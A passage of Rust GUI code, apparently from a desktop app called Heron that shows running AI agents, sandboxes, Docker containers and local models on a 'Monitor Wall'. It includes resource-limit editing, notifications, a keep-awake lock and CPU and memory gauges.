    /// Schedules at most one throttled `tern capture` subprocess when the Monitor Wall is focused
    /// on the Agents tab. Pauses completely when unfocused or covered by Studio/History/Settings.
    fn maybe_capture_wall_pane(&mut self) -> Task<Message> {
        let candidates = self.wall_pane_targets();
        let Some(target) = self.wall_feed.next_due(
            std::time::Instant::now(),
            self.focused,
            self.on_agents_wall(),
            &candidates,
        ) else {
            return Task::none();
        };
        let capturer = self.pane_capturer;
        let pane = target.pane;
        let last_output = target.last_output;
        Task::perform(
            background(move || capturer(pane, crate::wall_feed::CAPTURE_LINES).ok()),
            move |lines| Message::WallFeedCaptured {
                pane,
                last_output,
                lines,
            },
        )
    }

    /// All `view::watch` wants currently active for `self.open` (shared by `subscription()` and
    /// `leave_view()` so cache retention and live subscriptions always match exactly).
    fn active_wants(&self) -> Vec<Want> {
        let mut wants = self.open_thing().map(Want::of).unwrap_or_default();
        wants.extend(self.file_wants());
        wants.extend(self.changes_wants());
        if self.open == Some(Open::Studio) {
            for actor in &self.studio.actors {
                if let Some(item) = self.things().iter().find(|item| item.id == actor.item_id)
                    && let Detail::Agent {
                        session_file: Some(file),
                        ..
                    } = &item.detail
                {
                    let want = Want::Session {
                        session_file: file.clone(),
                    };
                    if !wants.contains(&want) {
                        wants.push(want);
                    }
                }
            }
        } else if self.focused && self.on_agents_wall() {
            for want in self.wall_session_wants() {
                if !wants.contains(&want) {
                    wants.push(want);
                }
            }
        }
        wants
    }

    /// What a Docker container may use now, once its view has read it: by Docker's full id for
    /// the container, `id`.
    fn docker_limits(&self, id: &str) -> Option<&change::DockerLimits> {
        match self.seen.get(&Want::DockerLimits { id: id.to_owned() }) {
            Some(Seen::Limits(limits)) => Some(limits),
            _ => None,
        }
    }

    /// The change typed into `item`'s view: `None` when nothing typed differs from what it
    /// has now, and in words what is wrong with something typed.
    fn edit_of(&self, item: &Item) -> Result<Option<Edit>, String> {
        let typed = |limit| {
            self.typed_limits
                .get(&limit)
                .map(|text| text.trim())
                .filter(|text| !text.is_empty())
        };
        match (&item.ending, &item.detail) {
            (Some(Ending::Sandbox { name }), Detail::Incus { limits, .. }) => {
                let cpus = typed(Limit::Cpus).map(|text| whole(text, "Processors")).transpose()?;
                let memory_mib = typed(Limit::Memory).map(|text| mib(text, "Memory")).transpose()?;
                let disk_gib = typed(Limit::Disk).map(|text| whole(text, "Disk")).transpose()?;
                if let (Some(asked), Some(now)) = (disk_gib, limits.disk_gib)
                    && u64::from(asked) < now
                {
                    return Err(format!("A disk can only grow: it has {now} GB now."));
                }
                let minutes = typed(Limit::Minutes).map(|text| whole(text, "Time left")).transpose()?;
                let change = heron_core::incus::Change {
                    cpus: cpus.filter(|cpus| Some(*cpus) != limits.cpus),
                    memory_mib: memory_mib.filter(|mib| Some(*mib) != limits.memory_mib),
                    disk_gib: disk_gib.map(u64::from).filter(|gib| Some(*gib) != limits.disk_gib),
                    // Counted from the clock now, not from the last news, which can be seconds old.
                    expires_at: minutes
                        .filter(|minutes| Some(u64::from(*minutes)) != self.minutes_left(item))
                        .map(|minutes| heron_core::incus::now() + 60 * u64::from(minutes)),
                };
                Ok((change != heron_core::incus::Change::default()).then(|| Edit::Sandbox {
                    name: name.clone(),
                    change,
                }))
            }
            (Some(Ending::Container { id, name, .. }), Detail::Docker { .. }) => {
                let now = self.docker_limits(id).cloned().unwrap_or_default();
                let cpus = typed(Limit::Cpus)
                    .map(|text| match text.parse::<f64>() {
                        Ok(cpus) if cpus > 0.0 => Ok(cpus),
                        _ => Err("Processors must be a number above 0, like 2 or 0.5.".to_owned()),
                    })
                    .transpose()?;
                let memory_mib = typed(Limit::Memory).map(|text| mib(text, "Memory")).transpose()?;
                let restart = typed(Limit::Restart).map(str::to_owned);
                let change = DockerChange {
                    cpus: cpus.filter(|cpus| Some(*cpus) != now.cpus),
                    memory_mib: memory_mib.filter(|mib| Some(*mib) != now.memory_mib),
                    restart: restart.filter(|restart| *restart != now.restart),
                };
                Ok((change != DockerChange::default()).then(|| Edit::Container {
                    id: id.clone(),
                    name: name.clone(),
                    change,
                }))
            }
            _ => Ok(None),
        }
    }

    /// Asks a harness which models it can use, unless that is known or being asked.
    fn want_models(&mut self, harness: Harness) -> Task<Message> {
        if matches!(self.models.get(&harness), Some(Models::Loading | Models::Ready(_))) {
            return Task::none();
        }
        self.models.insert(harness, Models::Loading);
        Task::perform(
            background(move || harness.models().map_err(|error| format!("{error:#}"))),
            move |listed| Message::Models(harness, listed),
        )
    }

    /// The first thing to do when the window opens: the view for a new task, when it is the
    /// one open from the start, needs its list of models and folders; History asks its index;
    /// an open agent view refreshes its typing state.
    pub fn first_task(&mut self) -> Task<Message> {
        let mut tasks = Vec::new();
        match self.open {
            Some(Open::NewTask) => {
                tasks.push(self.want_models(self.draft.harness));
                tasks.push(self.load_folders());
            }
            Some(Open::History) => tasks.push(self.enter_history()),
            Some(Open::Thing(_)) => tasks.push(self.refresh_tern_typing()),
            _ => {}
        }
        if self.day_night.is_window_desktop_sync() && self.desktop_last.is_none() {
            tasks.push(self.probe_desktop_mode());
        }
        Task::batch(tasks)
    }

    /// Where the model of a new agent is picked: a list to search, once it has been read.
    fn model_picker(&self) -> Element<'_, Message> {
        match self.models.get(&self.draft.harness) {
            Some(Models::Ready(models)) => {
                let own = (!self.draft.harness.needs_model()).then(|| DEFAULT_MODEL.to_owned());
                let picked = self.draft.model.clone().or(own).map(ModelName);
                combo_box(models, "Type to search", picked.as_ref(), |model: ModelName| {
                    Message::Model(model.0)
                })
                .padding(FIELD_PAD)
                .size(look::SMALL)
                .font(look::DEFAULT_FONT)
                .input_style(look::field)
                .menu_style(look::menu)
                .into()
            }
            Some(Models::Failed(problem)) => fact(
                match self.draft.harness.needs_model() {
                    true => format!("Its models could not be listed ({problem}), and it needs one picked."),
                    false => format!("Its models could not be listed ({problem}); it will use its own choice."),
                },
                ON_VIEW,
            )
            .wrapping(Wrapping::WordOrGlyph)
            .into(),
            Some(Models::Loading) | None => fact("Reading its models…", ON_VIEW_SOFT).into(),
        }
    }

    /// Loads folders a new agent could work in asynchronously, so `update()` never blocks on
    /// `copy::records()` or `~/Projects`.
    fn load_folders(&mut self) -> Task<Message> {
        self.draft.folders_loading = true;
        let agent_folders: Vec<(String, Option<String>)> = self
            .things()
            .iter()
            .filter_map(|item| match &item.detail {
                Detail::Agent {
                    folder: Some(folder),
                    worker,
                    ..
                } => Some((folder.clone(), worker.as_ref().map(|w| w.id.clone()))),
                _ => None,
            })
            .collect();
        let copy_records = self.copy_records;
        Task::perform(
            background(move || list_folders(&agent_folders, copy_records)),
            Message::Folders,
        )
    }

    pub fn subscription(&self) -> Subscription<Message> {
        let mut all = vec![Subscription::run_with((), lookout::start).map(Message::Watch)];
        // Notifications wait while the window is in front.
        all.push(event::listen_with(focus));
        // A view's own sources are read only while it is open: closing it ends them.
        let wants = self.active_wants();
        if self.open == Some(Open::Studio) {
            // Frames only while somebody walks: a room of seated agents has nothing to draw
            // between two steps.
            if self.studio.anyone_walking() {
                all.push(Subscription::run_with(STUDIO_FRAME_MS, every).map(studio_frame));
            } else {
                all.push(Subscription::run_with(STUDIO_STEP_MS, every).map(studio_step));
            }
            if self.studio.is_typing() {
                all.push(Subscription::run_with(STUDIO_TYPE_MS, every).map(studio_type));
            }
        }
        all.extend(
            wants
                .into_iter()
                .map(|want| Subscription::run_with(want, view::watch).map(Message::View)),
        );
        all.extend(
            self.clock_period()
                .map(|millis| Subscription::run_with(millis, every).map(|()| Message::Tick)),
        );
        if self.day_night.is_window_clock_sync() || (self.open == Some(Open::Studio) && self.day_night.studio_sky_auto)
        {
            all.push(Subscription::run_with(SYNC_CLOCK_MS, every).map(|()| Message::DaySyncTick));
        } else if self.focused && self.day_night.is_window_desktop_sync() {
            // Asking the desktop starts a program: only while the window is in front. Coming
            // to the front asks at once (`Message::Focus`), so nothing is missed behind.
            all.push(Subscription::run_with(SYNC_DESKTOP_MS, every).map(|()| Message::DaySyncTick));
        }
        let wall_panes = self.wall_pane_targets();
        if self
            .wall_feed
            .is_polling(self.focused, self.on_agents_wall(), &wall_panes)
        {
            all.push(Subscription::run_with(crate::wall_feed::TICK_MS, every).map(|()| Message::WallFeedTick));
        }
        if self.blinking() {
            all.push(Subscription::run_with(BLINK_MILLIS, every).map(|()| Message::Blink));
        }
        // What holds a memory is read only while its card is open. Keys listen whenever Escape
        // can close that card, Studio or Settings, or `n` can jump to an agent that needs you;
        // Alt+N is caught by the window itself (`view`), before a text field can type it.
        if let Some(gauge) = self.inspecting {
            all.push(Subscription::run_with(Want::Holders(gauge), view::watch).map(Message::View));
        }
        if self.inspecting.is_some()
            || matches!(
                self.open,
                Some(Open::Studio | Open::Settings | Open::Thing(_) | Open::NewTask)
            )
            || !self.needs_you().is_empty()
        {
            all.push(keyboard::listen().filter_map(keys));
        }
        all.extend(self.history_subscriptions());
        Subscription::batch(all)
    }

    /// How often the window has to redraw without any news, in milliseconds: only as often
    /// as something on it counts time. With nothing to count, it stays still.
    fn clock_period(&self) -> Option<u64> {
        let things = self.things();
        let last_stretch = things
            .iter()
            .any(|item| self.seconds_left(item).is_some_and(|left| left <= LAST_STRETCH));
        if self.history.anything_running(self.now) || last_stretch {
            Some(1000)
        } else if !things.is_empty() || !self.history.is_empty() {
            Some(30_000)
        } else {
            None
        }
    }

    /// Whether `item` is in use right now, by a real sign: an agent that is at work, a
    /// sandbox with a command running in it.
    fn in_use(&self, item: &Item) -> bool {
        match &item.detail {
            Detail::Incus { template: Some(_), .. } => self.command_in(item).is_some(),
            _ => item.running && item.active,
        }
    }

    /// The command running in a sandbox right now, by the action log. One that is stopped
    /// runs none, whatever the log says: a call whose result was never written stays open there.
    fn command_in<'a>(&'a self, item: &'a Item) -> Option<&'a Action> {
        self.history.running_in(&item.name, self.now).filter(|_| item.running)
    }

    /// Whether anything on the wall is in use, which is all the live sign and the blink say.
    fn blinking(&self) -> bool {
        self.things().iter().any(|item| self.in_use(item))
    }

    /// Holds the lock that keeps the PC from going to sleep while something is in use, the same
    /// as the live sign says, and the switch lets it; names what is in use in it; and lets go
    /// of it otherwise. Asked after every message, it takes the lock anew only when what is in
    /// use has changed.
    fn keep_awake(&mut self) {
        self.awake.alive();
        let allowed = self.switches.is_on(Switch::Awake);
        let in_use = self
            .things()
            .iter()
            .filter(|item| allowed && self.in_use(item))
            .map(|item| item.name.as_str());
        if self.awake.is_for(in_use.clone()) {
            return;
        }
        let names = in_use.map(str::to_owned).collect();
        if let Err(error) = self.awake.keep(names) {
            eprintln!("heron: could not keep the PC awake: {error}");
        }
    }

    /// Tells the desktop what is new on the wall since the last look, unless the window is in
    /// front of you, where you see it anyway, or notifications are switched off. Agent events
    /// that happen while you are not looking at that agent also mark its card as unseen ("new").
    fn tell(&mut self) -> Task<Message> {
        let (items, meters, sources) = self.sight.as_ref().map_or((&[][..], &[][..], &[][..]), |sight| {
            (&sight.items[..], &sight.meters[..], &sight.sources[..])
        });
        let forms = &self.forms;
        let news = self.watch.news(
            items,
            meters,
            sources,
            &self.accepted,
            heron_core::incus::now(),
            |item, ask| headline(forms, item, ask),
        );
        let open_id = match &self.open {
            Some(Open::Thing(id)) => Some(id.as_str()),
            _ => None,
        };
        for notice in &news {
            let is_agent = items
                .iter()
                .any(|item| item.id == notice.item && item.kind == Kind::Agent);
            if is_agent && (!self.focused || open_id != Some(notice.item.as_str())) {
                self.unseen.insert(notice.item.clone());
            }
        }
        self.unseen.retain(|id| items.iter().any(|item| item.id == *id));
        if self.focused || !self.switches.is_on(Switch::Notify) {
            return Task::none();
        }
        let notifier = self.notifier;
        Task::batch(news.into_iter().map(|notice| {
            Task::future(background(move || match notifier(&notice) {
                Ok(opened) => opened.then_some(notice.item),
                Err(error) => {
                    eprintln!("heron: could not show a notification: {error:#}");
                    None
                }
            }))
            .and_then(|item| Task::done(Message::Raise(item)))
        }))
    }

    /// What needs your attention, in order: open questions first (oldest first), an agent's or a
    /// sandbox's; then unseen or waiting agents (unseen first, then oldest first).
    fn needs_you(&self) -> Vec<&Item> {
        let mut waiting: Vec<(u8, u64, &Item)> = self
            .things()
            .iter()
            .filter_map(|item| {
                let asks = match &item.detail {
                    Detail::Agent { asks, .. } | Detail::Incus { asks, .. } => asks,
                    _ => return None,
                };
                let is_agent = item.kind == Kind::Agent;
                let unseen = self.unseen.contains(&item.id);
                if !asks.is_empty() {
                    let oldest = asks.iter().map(|ask| ask.at).min().unwrap_or(u64::MAX);
                    Some((0, oldest, item))
                } else if is_agent && unseen {
                    Some((1, item.since.unwrap_or(u64::MAX), item))
                } else if is_agent && item.running && !item.active && item.knows_waiting() {
                    Some((2, item.since.unwrap_or(u64::MAX), item))
                } else {
                    None
                }
            })
            .collect();
        waiting.sort_by(|(a_rank, a_at, a), (b_rank, b_at, b)| {
            (a_rank, a_at, a.id.as_str()).cmp(&(b_rank, b_at, b.id.as_str()))
        });
        waiting.into_iter().map(|(_, _, item)| item).collect()
    }

    /// Writes `~/.local/state/heron/now.json` for Skua whenever what it shows has changed or ten
    /// seconds have passed.
    fn publish_status(&mut self) {
        let (Some(file), Some(sight)) = (&self.status_file, &self.sight) else {
            return;
        };
        let at = heron_core::incus::now();
        let now = status::Now::from_sight(sight, &self.accepted, self.blinking(), at);
        let unchanged = self
            .last_status
            .as_ref()
            .is_some_and(|before| before.same_body(&now) && at.saturating_sub(before.at) < 10);
        if unchanged {
            return;
        }
        let (file, turn) = (file.clone(), status::turn());
        self.last_status = Some(now.clone());
        // On a thread of its own, so a slow disk never holds the window; a write that ends
        // after a later one is dropped.
        thread::spawn(move || {
            let _ = status::write(&file, &now, turn);
        });
    }

    /// "Heron", in Skerrie Round, the typeface every Skerrie product writes its name in, with the
    /// live sign after it while something is in use: the user picked this place over the panel's
    /// heading, since the sign says the whole window has work going on.
    fn named(&self) -> Element<'_, Message> {
        let heading = look::product("Heron", Tone::Ink);
        match self.blinking() {
            true => row![heading, look::live(self.lit())]
                .spacing(look::S8)
                .align_y(Center)
                .into(),
            false => heading.into(),
        }
    }

    /// How far what blinks shows at this step, from 0 to 1.
    fn lit(&self) -> f32 {
        FADE[self.blink as usize % FADE.len()]
    }

    fn things(&self) -> &[Item] {
        self.sight.as_ref().map_or(&[], |sight| &sight.items)
    }

    /// The item `key` names: by its id; else a sandbox by its bare name, as the action log names
    /// one; else anything by its name, as `heron <name>` does. An agent's name is its terminal's
    /// title, which the agent can set to anything, a sandbox's name or another item's id too.
    fn find(&self, key: &str) -> Option<&Item> {
        let things = self.things();
        let sandbox = |item: &&Item| matches!(&item.ending, Some(Ending::Sandbox { name }) if name == key);
        let by_id = things.iter().find(|item| item.id == key);
        by_id
            .or_else(|| things.iter().find(sandbox))
            .or_else(|| things.iter().find(|item| item.name == key))
    }

    fn open_thing(&self) -> Option<&Item> {
        match &self.open {
            Some(Open::Thing(key)) => self.find(key),
            _ => None,
        }
    }

    /// Every open question on the wall, with what asks it: an agent, or a sandbox that tried a
    /// site.
    fn questions(&self) -> impl Iterator<Item = (&Item, &Ask)> {
        self.things().iter().flat_map(|item| match &item.detail {
            Detail::Agent { asks, .. } | Detail::Incus { asks, .. } => asks.iter().map(|ask| (item, ask)).collect(),
            _ => Vec::new(),
        })
    }

    fn question(&self, key: &str) -> Option<(&Item, &Ask)> {
        self.questions().find(|(item, ask)| ask_key(item, ask) == key)
    }

    /// A question in a few words.
    fn headline(&self, item: &Item, ask: &Ask) -> String {
        headline(&self.forms, item, ask)
    }

    fn now_secs(&self) -> u64 {
        self.now.duration_since(UNIX_EPOCH).map_or(0, |since| since.as_secs())
    }

    /// The time a sandbox has left before the timer deletes it, which counts whether it runs,
    /// is paused or is stopped.
    fn seconds_left(&self, item: &Item) -> Option<u64> {
        match &item.detail {
            Detail::Incus {
                expires_at: Some(at), ..
            } => Some(at.saturating_sub(self.now_secs())),
            _ => None,
        }
    }

    /// The time a sandbox has left, to the nearest minute, as its field shows it and as the
    /// question before a change says it.
    fn minutes_left(&self, item: &Item) -> Option<u64> {
        self.seconds_left(item).map(|left| (left + 30) / 60)
    }

    /// The window. Alt+N opens the next agent that needs you from anywhere in it, also while a
    /// text field has the focus.
    pub fn view(&self) -> Element<'_, Message> {
        next_key::NextKey::new(
            responsive(move |size| self.page(size)),
            Message::NextNeedsYou { bare: false },
        )
        .into()
    }

    /// The theme of the mode the window is in. Every style asks it for the palette.
    pub fn theme(&self) -> iced::Theme {
        look::theme(self.mode)
    }

    fn page(&self, size: Size) -> Element<'_, Message> {
        let short = size.height < SHORT;
        let wall = |width| self.wall(width, short);
        let (base, modal): (Element<'_, Message>, Option<Element<'_, Message>>) = match &self.open {
            None => (wall(size.width).into(), None),
            // History, Studio and Changes take the whole window.
            Some(Open::History) => (self.history(size.width), None),
            Some(Open::Studio) => (self.studio_page(size), None),
            Some(Open::Changes(item_id)) => (self.changes_view(item_id, size.width), None),
            // Clicking any monitor card, Settings, or Give an agent a task opens a centered
            // 70s/80s/90s CRT security-monitor modal over the full Monitor Wall.
            Some(open) => (wall(size.width).into(), Some(self.monitor_modal(open, size))),
        };
        // Keep the wall in slot 0 of the stack whether or not a modal stands above it so Iced
        // never resets wall scroll state when opening/closing a monitor modal or memory card.
        let mut layers = vec![base];
        if let Some(modal) = modal {
            let over = mouse_area(center(opaque(modal)).style(look::scrim)).on_press(Message::Close);
            layers.push(opaque(over));
        }
        if let Some((meter, colour)) = self.inspecting.and_then(|gauge| self.meter(gauge)) {
            let card = holding::card(meter, colour, self.seen.get(&Want::Holders(meter.gauge)), size);
            let over = mouse_area(center(opaque(card)).style(look::scrim)).on_press(Message::Uninspect);
            layers.push(opaque(over));
        }
        iced::widget::Stack::with_children(layers).into()
    }

    /// The dial of `gauge`, and its colour, while the panel shows it.
    fn meter(&self, gauge: Gauge) -> Option<(&Meter, Color)> {
        let sight = self.sight.as_ref()?;
        sight
            .meters
            .iter()
            .find(|meter| meter.gauge == gauge)
            .map(|meter| (meter, Self::gauge_colour(meter.gauge)))
    }

    /// The colour of a memory dial: pink for RAM, then each card by its own number.
    fn gauge_colour(gauge: Gauge) -> Color {
        look::trace_colour(match gauge {
            Gauge::Ram => None,
            Gauge::Card(index) => Some(index),
        })
    }

    // ---- the wall --------------------------------------------------------------------------

    /// The first line of the wall: the app, what is going on in one line, and the ways to
    /// other views.
    fn top_line(&self, width: f32) -> Element<'_, Message> {
        let buttons = look::takes(
            NEW_TASK.len() + STUDIO.len() + HISTORY.len() + SETTINGS.len(),
            look::SMALL,
        ) + 8.0 * BUTTON_PAD;
        let room = width - 2.0 * MARGIN - ICON - buttons - 5.0 * BETWEEN;
        let subtitle = self.subtitle();
        row![
            image(self.icon.clone()).width(ICON).height(ICON),
            column![
                self.named(),
                container(fact(cut(&subtitle, look::fits(room, look::SMALL)), Tone::Soft)).clip(true),
            ]
            .width(Fill),
            press(NEW_TASK, Press::Main, Message::Open(Open::NewTask)),
            press(STUDIO, Press::Second, Message::Open(Open::Studio)),
            press(HISTORY, Press::Second, Message::Open(Open::History)),
            press(SETTINGS, Press::Second, Message::Open(Open::Settings)),
        ]
        .spacing(BETWEEN)
        .align_y(Center)
        .into()
    }

    /// What the top line says under the app's name: what is going on, that the PC is kept
    /// awake while it is, and the key to what needs you while something does.
    fn subtitle(&self) -> String {
        let mut subtitle = self.summary();
        if self.awake.is_held() {
            subtitle.push_str(" · ");
            subtitle.push_str(AWAKE);
        }
        if self.open.is_none() && !self.needs_you().is_empty() {
            subtitle.push_str(" · press n for next");
        }
        subtitle
    }

    /// The panel under the top line, in two groups, each with its heading: how busy the
    /// processor and each graphics card were, as waves with their legend, and how full the PC's
    /// memory and each card's are, as dials. A wave and a dial of the same colour are of the
    /// same thing. Under both, how far back the waves reach: the last five minutes, which the
    /// window holds itself, or the last hour, 24 hours or 7 days of what was written down; over
    /// those the memories are waves too, in place of the dials. In a `short` window the waves
    /// are lower and lose their time labels, and the dials are smaller and lose their totals,
    /// so that what is under the panel still shows. A card is named in full in the legend
    /// where `width`, the wall's, leaves room for that.
    fn panel<'a>(&'a self, sight: &'a Sight, short: bool, width: f32) -> Element<'a, Message> {
        let now = |trace: &Trace| {
            trace
                .percent
                .last()
                .map_or_else(|| "…".to_owned(), |busy| format!("{busy}%"))
        };
        let heading = match short {
            true => format!("How busy, {}", self.span.words()),
            false => "How busy".to_owned(),
        };
        let waves_room = (width - 2.0 * MARGIN - 2.0 * look::S20 - look::S32) * 0.62;
        let in_full: f32 = sight
            .busy
            .iter()
            .map(|trace| {
                let words = trace.label(true).len() + 1 + now(trace).len();
                look::S12 + look::S8 + look::S16 + look::takes(words, look::SMALL)
            })
            .sum();
        let roomy = look::takes(heading.len(), look::BODY) + in_full <= waves_room;
        let legend = sight.busy.iter().map(|trace| {
            let colour = look::trace_colour(trace.card);
            let label = format!("{} {}", trace.label(roomy), now(trace));
            row![look::chip(colour), fact(label, ON_VIEW)]
                .spacing(look::S8)
                .align_y(Center)
                .into()
        });
        let height = if short { WAVES_SHORT } else { WAVES };
        let plot: Element<'a, Message> = match self.span {
            Span::Live => container(
                canvas(graph::Waves {
                    traces: &sight.busy,
                    cache: &self.waves,
                })
                .width(Fill)
                .height(height),
            )
            .padding(look::S4)
            .width(Fill)
            .style(look::scope_well)
            .into(),
            _ => self.over(|spread| spread.busy.as_slice(), "CPU", true, &self.busy_over, height),
        };
        let plot = self.timed(plot, short, waves_room);
        let gap = if short { look::S8 } else { look::S12 };
        let waves = column![
            row![
                name(heading, ON_VIEW),
                space().width(Fill),
                Row::with_children(legend).spacing(look::S16).align_y(Center),
            ]
            .align_y(Center),
            plot,
        ]
        .spacing(gap)
        .width(Length::FillPortion(62));
        let memory_room = (width - 2.0 * MARGIN - 2.0 * look::S20 - look::S32) * 0.38;
        // What each dial leaves for the words under its ring.
        let count = sight.meters.len().max(1) as f32;
        let under_room = (memory_room - look::S8 * (count - 1.0)) / count - 2.0 * look::S4;
        let dials = sight
            .meters
            .iter()
            .map(|meter| dial(meter, Self::gauge_colour(meter.gauge), short, under_room));
        let memory_heading = name("Memory in use", ON_VIEW);
        let memory_face = match self.span {
            Span::Live => Row::with_children(dials).spacing(look::S8).into(),
            _ => {
                let plot = self.over(|spread| spread.memory.as_slice(), "RAM", false, &self.full_over, height);
                self.timed(plot, short, memory_room)
            }
        };
        let memory = column![memory_heading, memory_face]
            .spacing(gap)
            .width(Length::FillPortion(38));
        let spans = Span::ALL.map(|span| history_view::choice(span.words(), span == self.span, Message::Span(span)));
        let mut bottom = Row::with_children(spans).spacing(look::S8).align_y(Center);
        // On longer spans the dials are hidden, so card warnings still show right beside them.
        if self.span != Span::Live {
            let alerts: Vec<Element<'_, Message>> = sight
                .meters
                .iter()
                .filter_map(|meter| {
                    let Gauge::Card(index) = meter.gauge else {
                        return None;
                    };
                    let warning = meter.card_warning(24)?;
                    let plate = warned(format!("Card {index}: {warning}"));
                    Some(
                        button(plate)
                            .padding(0)
                            .style(look::gauge)
                            .on_press(Message::Inspect(meter.gauge))
                            .into(),
                    )
                })
                .collect();
            if !alerts.is_empty() {
                bottom = bottom
                    .push(space().width(Fill))
                    .push(Row::with_children(alerts).spacing(look::S8).align_y(Center));
            }
        }
        let face =
            column![row![waves, memory].spacing(look::S32), bottom].spacing(if short { look::S12 } else { look::S16 });
        let face = container(face)
            .padding([look::S16, look::S20])
            .width(Fill)
            .style(look::panel);
        container(face)
            .padding(Padding::ZERO.top(1))
            .style(look::panel_rim)
            .into()
    }

    /// `plot` with the times of the span picked under it, aligned to the LED strips inside the
    /// lanes; in a `short` window without them.
    fn timed<'a>(&self, plot: Element<'a, Message>, short: bool, room: f32) -> Element<'a, Message> {
        match short {
            true => plot,
            false => {
                let left = look::S4 + graph::LANE_LEFT;
                let right = look::S4 + graph::LANE_RIGHT;
                let track_room = (room - left - right).max(80.0);
                let labels = container(times(self.span, track_room))
                    .padding(Padding::ZERO.left(left).right(right))
                    .width(Fill);
                column![plot, labels].spacing(look::S8).into()
            }
        }
    }

    /// The lanes over the span picked, longer than five minutes, of what `which` takes from
    /// what was read for it, drawn into `cache`, `height` tall; until there are any, why not,
    /// in their place. `close_range`: lanes that stayed low are drawn closer (how busy, not
    /// how full).
    fn over<'a>(
        &'a self,
        which: fn(&Spread) -> &[Series],
        primary_label: &'static str,
        close_range: bool,
        cache: &'a canvas::Cache,
        height: f32,
    ) -> Element<'a, Message> {
        let words = match self.spread.as_ref().filter(|(span, _)| *span == self.span) {
            None => "Reading what was recorded…".to_owned(),
            Some((_, Err(why))) => format!("Could not read what was recorded: {why}"),
            Some((_, Ok(spread))) if spread.is_empty() => {
                format!("Nothing was recorded in {}.", self.span.in_words())
            }
            Some((_, Ok(spread))) => {
                let series = which(spread);
                return container(
                    canvas(graph::Stretch {
                        series,
                        primary_label,
                        close_range,
                        cache,
                    })
                    .width(Fill)
                    .height(height),
                )
                .padding(look::S4)
                .width(Fill)
                .style(look::scope_well)
                .into();
            }
        };
        container(fact(words, ON_VIEW_SOFT).wrapping(Wrapping::Word))
            .width(Fill)
            .height(height)
            .align_y(Center)
            .into()
    }

    /// Reads, in the background, what the panel draws over the span picked, when that is
    /// longer than five minutes.
    fn read_spread(&self) -> Task<Message> {
        let span = self.span;
        if span == Span::Live {
            return Task::none();
        }
        let spreader = self.spreader;
        Task::perform(
            background(move || spreader(span.minutes(), SystemTime::now()).map_err(|error| format!("{error:#}"))),
            move |spread| Message::Spread(span, spread),
        )
    }

    /// What is going on, in one line: how many agents there are, how much of their shared
    /// budget the sandboxes use, and what did not answer. What is not on this PC is no fault
    /// (its tab says so), and neither is Ollama not running.
    fn summary(&self) -> String {
        let Some(sight) = &self.sight else {
            return "Looking at what runs on this PC".to_owned();
        };
        let failed: Vec<String> = sight
            .sources
            .iter()
            .filter(|source| source.name != "ollama" && source.failed().is_some())
            .map(|source| wall::said(source.name))
            .collect();
        let agents = sight
            .items
            .iter()
            .filter(|item| item.kind == Kind::Agent && item.running);
        let (agents, asking) = agents.fold((0, 0), |(agents, asking), item| {
            let asks = matches!(&item.detail, Detail::Agent { asks, .. } if !asks.is_empty());
            (agents + 1, asking + usize::from(asks))
        });
        let agents = match (agents, asking) {
            (0, _) => "No agent runs".to_owned(),
            (1, 0) => "1 agent".to_owned(),
            (1, _) => "1 agent, and it asks you".to_owned(),
            (agents, 0) => format!("{agents} agents"),
            (agents, 1) => format!("{agents} agents, 1 asks you"),
            (agents, asking) => format!("{agents} agents, {asking} ask you"),
        };
        let used = &sight.budget;
        let Budget {
            max_sandboxes,
            max_cpus,
            max_memory_mib,
            max_disk_gib,
        } = self.budget;
        let line = match used.sandboxes {
            0 => agents,
            sandboxes => format!(
                "{agents}. Sandboxes use {sandboxes} of {max_sandboxes} places, {} of {max_cpus} CPUs, {} of {} GB memory, {} of {max_disk_gib} GB disk",
                used.cpus,
                used.memory_mib >> 10,
                max_memory_mib >> 10,
                used.disk_gib
            ),
        };
        match failed.as_slice() {
            [] => line,
            [one] => format!("{line} · {one} did not answer"),
            [some @ .., last] => format!("{line} · {} and {last} did not answer", some.join(", ")),
        }
    }

    /// Collects up to `limit` clean, sanitized live telemetry lines for a monitor card's recessed
    /// dark CRT viewport, merging `doing.note` (open ask / `last_deed` / worker reply), `Want::Session`
    /// thought/said/deeds, throttled `tern capture` pane output, and workspace path fallback.
    fn monitor_lines(&self, item: &Item, doing: &Doing, limit: usize) -> Vec<(String, bool)> {
        let mut lines: Vec<(String, bool)> = Vec::with_capacity(limit);
        let push_raw = |lines: &mut Vec<(String, bool)>, raw: &str, is_code: bool| {
            if lines.len() >= limit {
                return;
            }
            let trimmed = raw.trim();
            if !trimmed.is_empty() && !lines.iter().any(|(existing, _)| existing == trimmed) {
                lines.push((trimmed.to_owned(), is_code));
            }
        };
        let push_prose = |lines: &mut Vec<(String, bool)>, raw: &str| {
            if lines.len() >= limit {
                return;
            }
            let cleaned = prose::plain(raw);
            push_raw(lines, &cleaned, false);
        };

        if let Some((note, is_code)) = &doing.note {
            if *is_code {
                push_raw(&mut lines, note, true);
            } else {
                push_raw(&mut lines, note, false);
            }
        }

        if let Some((deeds, words)) = self.session_of(item) {
            if item.active {
                if let Some(thought) = &words.thought {
                    for line in thought.lines() {
                        push_prose(&mut lines, line);
                    }
                }
                if let Some(last) = deeds.last() {
                    push_raw(
                        &mut lines,
                        &format!("{} {}", last.tool, look::short_path(&last.what)),
                        true,
                    );
                }
            }
            if let Some(said) = &words.said {
                for line in said.lines() {
                    push_prose(&mut lines, line);
                }
            }
            if !item.active
                && let Some(thought) = &words.thought
            {
                for line in thought.lines() {
                    push_prose(&mut lines, line);
                }
            }
        }

        if let Detail::Agent { pane: Some(pane), .. } = item.detail
            && let Some(captured) = self.wall_feed.lines(pane)
        {
            for line in captured.iter().rev() {
                push_raw(&mut lines, line, true);
            }
        }

        match &item.detail {
            Detail::Agent {
                folder: Some(folder), ..
            } => {
                if lines.is_empty() {
                    push_raw(&mut lines, &look::short_path(folder), true);
                }
            }
            Detail::Model { loaded, .. } => {
                for model in loaded {
                    push_raw(
                        &mut lines,
                        &format!("{} · {}", model.name, look::memory(model.memory_mib)),
                        false,
                    );
                }
            }
            _ => {}
        }

        lines
    }

    /// One thing on the Monitor Wall (Direction B — Tinted Clay Chassis): a near-square sculpted 3D
    /// polymer-clay monitor housing (`~1.26:1` at 1280×800) holding a taller fixed-height recessed
    /// dark phosphor CRT viewport (`#121823`) with cleanly wrapped live agent activity and a tactile
    /// bottom status strip.
    fn thing<'a>(&'a self, item: &'a Item, column_width: f32, even: bool) -> Element<'a, Message> {
        let crt_room = (column_width - 2.0 * crate::wall_clay::CLAY_PAD_H - 20.0).max(80.0);
        let doing = self.doing(item);
        let square = self.square(item, &doing);
